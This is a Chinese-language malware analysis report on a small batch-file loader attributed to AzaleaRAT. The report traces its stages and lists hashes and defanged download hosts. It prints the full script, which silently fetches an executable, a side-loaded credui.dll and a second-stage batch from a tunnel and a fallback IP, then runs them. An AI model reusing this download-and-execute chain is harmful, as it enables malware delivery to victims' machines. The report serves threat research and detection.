# [sample] AzaleaRAT TryCloudflare 隧道与裸 IP 双源拉取 Adobe 宿主侧加载 `credui.dll` 批处理加载器样本（t.bat · 1a87bd59）

* **攻击类型**：其他用户行为诱骗（Windows 静默批处理双源下载与 DLL 侧加载投递链） · 在随机化的 `%LOCALAPPDATA%\Temp\hh<RANDOM>` 目录中采用 `TryCloudflare` 临时云隧道与裸 IP 高位端口双源冗余容灾，静默下载并后台拉起 `adobe_licensing_wf.exe` 侧加载同目录 `credui.dll`，随后再将二阶段批处理 `BUILD_061df299b0.bat` 重命名为 `p.dat` 重定向临时目录并接力执行
* **活跃时间与地区**：2026-12-03 首次捕获（MalwareBazaar_Live_2026，原始关联文件名 `t.bat`） · 目标国家/地区、受害规模与涉案金额未在原档案披露
* **涉事软件与样本**：
  * **样本载体与体积**：原始关联文件名 `t.bat`（实测 `872` 字节、`14` 行纯明文批处理脚本；原归档另记加密包 SHA-256 `62c1bf959bffad02d0fd96337f7c2d10f836d440eba85057182553ff970a2234`）
  * **恶意家族与投递组件**：情报归属 `AzaleaRAT`；投递/侧加载目标组件 `adobe_licensing_wf.exe`、`credui.dll`、`BUILD_061df299b0.bat`（本地落盘更名为 `p.dat`）
  * **双源分发地址（已去活）**：主源 `hxxps://price-yea-doctors-oxygen[.]trycloudflare[.]com/`；备源 `hxxp://170[.]75[.]167[.]18:28999/`（两源均对应托管 `/adobe_licensing_wf[.]exe`、`/credui[.]dll` 与 `/BUILD_061df299b0[.]bat`）
  * **SHA-256**：`1a87bd5904bf9321c7a8ebe076bf6894decf554c9f31dc83662e49572e9bb6da`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/AzaleaRAT_1a87bd5904bf_1a87bd5904bf9321c7a8ebe076bf6894decf554c9f31dc83662e49572e9bb6da.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/AzaleaRAT_1a87bd5904bf9321.bat`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：极简批处理加载器触发与随机化临时目录隔离

* **行为序列与强迫交互**：
  1. 样本以 `872` 字节极简纯文本批处理脚本（归档关联名 `t.bat`）形式投递，自身不含任何可见登录框、假密码弹窗或权限授予提示 UI，依托上游压缩包或诱饵快捷方式诱导受害者触发运行。
  2. 脚本启动后关闭命令回显并开启本地环境变量作用域（`@echo off`、`setlocal`），将三个 `%RANDOM%` 伪随机数组合拼接为独立目录 `%LOCALAPPDATA%\Temp\hh%RANDOM%%RANDOM%%RANDOM%` 及其 `t` 子目录，并屏蔽建目录输出信息。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地 `872` 字节实样无任何面向用户的界面文案或提示语）。

#### 阶段 2：TryCloudflare 隧道与裸 IP 双源容灾下载侧加载三件套

* **行为序列与强迫交互**：
  1. 脚本利用系统内置 `curl.exe`（附带 `-sf -m 45` 静默失败与 `45` 秒超时参数）优先从临时云隧道域名 `hxxps://price-yea-doctors-oxygen[.]trycloudflare[.]com` 依次拉取 `adobe_licensing_wf.exe` 与 `credui.dll` 至随机创建的临时目录。
  2. 为防止免费 `trycloudflare.com` 临时隧道被迅速封停导致投放失败，脚本对每一份组件的下载均采用批处理条件或操作符 `||` 拼接裸 IP 高端口备源 `hxxp://170[.]75[.]167[.]18:28999`，在主源连接或状态码异常时无缝回落至备源。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：后台启动 `adobe_licensing_wf.exe` 侧加载 `credui.dll` 与二级批处理接力（含静态边界）

* **行为序列与强迫交互**：
  1. 宿主程序与同名动态链接库落盘同一随机临时目录后，脚本随即调用 `start "" /b "%D%\adobe_licensing_wf.exe"` 在后台静默启动 `adobe_licensing_wf.exe`，利用 Windows 应用程序目录优先加载机制触发对同路径恶意 `credui.dll` 的侧加载。
  2. 紧接着脚本继续通过相同双源链路下载 `BUILD_061df299b0.bat` 并将其保存为非脚本扩展名 `p.dat`，随即在后台拉起独立 `cmd.exe /c` 子进程切换工作目录至 `%D%`、将临时环境变量 `TEMP` 与 `TMP` 重定向至 `t` 子目录后执行 `call %D%\p.dat`，完成二阶段载荷投递与执行。
  3. 静态分析边界说明：本地 `872` 字节实样字节级证据完整证实了 TryCloudflare 与裸 IP 双源下载、`adobe_licensing_wf.exe`/`credui.dll` 后台拉起及 `p.dat` 二级接力链；由于远端服务器下发的 `adobe_licensing_wf.exe`、`credui.dll` 与 `BUILD_061df299b0.bat` 实体未随本单包样本落盘，Adobe 原厂数字签名真伪及 `AzaleaRAT` 家族归属均源于原样本归档情报标注，无法由当前批处理单文件字节直接核验。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（`credui.dll` 仅作为系统凭据界面组件同名侧加载文件名，脚本本身不展示任何授权或凭据窗口）。

---

### 真实样本静态逆向与代码对抗特征

* **TryCloudflare 快速隧道与裸 IP 逻辑或备援及扩展名伪装结构**：
  * 全文共 `14` 行明文批处理代码（`872` 字节），全部外联操作均以 `curl` 主源 `||` 备源实现容灾，并将二级批处理更名为 `.dat` 规避基于扩展名的本地执行监控（以下域名与 IP 已做去活处理）：
```text
@echo off
setlocal
set "R=%RANDOM%%RANDOM%%RANDOM%"
set "D=%LOCALAPPDATA%\Temp\hh%R%"
set "PT=%D%\t"
mkdir "%D%" >nul 2>nul
mkdir "%PT%" >nul 2>nul
curl -sf -m 45 -o "%D%\adobe_licensing_wf.exe" "hxxps://price-yea-doctors-oxygen[.]trycloudflare[.]com/adobe_licensing_wf[.]exe" || curl -sf -m 45 -o "%D%\adobe_licensing_wf.exe" "hxxp://170[.]75[.]167[.]18:28999/adobe_licensing_wf[.]exe"
curl -sf -m 45 -o "%D%\credui.dll" "hxxps://price-yea-doctors-oxygen[.]trycloudflare[.]com/credui[.]dll" || curl -sf -m 45 -o "%D%\credui.dll" "hxxp://170[.]75[.]167[.]18:28999/credui[.]dll"
start "" /b "%D%\adobe_licensing_wf.exe"
curl -sf -m 45 -o "%D%\p.dat" "hxxps://price-yea-doctors-oxygen[.]trycloudflare[.]com/BUILD_061df299b0[.]bat" || curl -sf -m 45 -o "%D%\p.dat" "hxxp://170[.]75[.]167[.]18:28999/BUILD_061df299b0[.]bat"
start "" /b cmd.exe /c "cd /d %D%&set TEMP=%PT%&set TMP=%PT%&call %D%\p.dat"
endlocal
exit /b
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原样本归档记录及本地落盘 `.bat` 实样静态逆向分析整理）。
* **真实下载样本**：
  * **来源池与元数据**：`MalwareBazaar_Live_2026` · 家族 `AzaleaRAT` · 原档案关联文件名 `t.bat`（首次捕获 `2026-12-03`）
  * **SHA-256**：`1a87bd5904bf9321c7a8ebe076bf6894decf554c9f31dc83662e49572e9bb6da`（原档案关联归档 SHA-256：`62c1bf959bffad02d0fd96337f7c2d10f836d440eba85057182553ff970a2234`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/AzaleaRAT_1a87bd5904bf_1a87bd5904bf9321c7a8ebe076bf6894decf554c9f31dc83662e49572e9bb6da.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/AzaleaRAT_1a87bd5904bf9321.bat`
  * **本地历史归档路径**：[1a87bd5904bf9321c7a8ebe076bf6894decf554c9f31dc83662e49572e9bb6da.bat](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/1a87bd5904bf9321/1a87bd5904bf9321c7a8ebe076bf6894decf554c9f31dc83662e49572e9bb6da.bat)
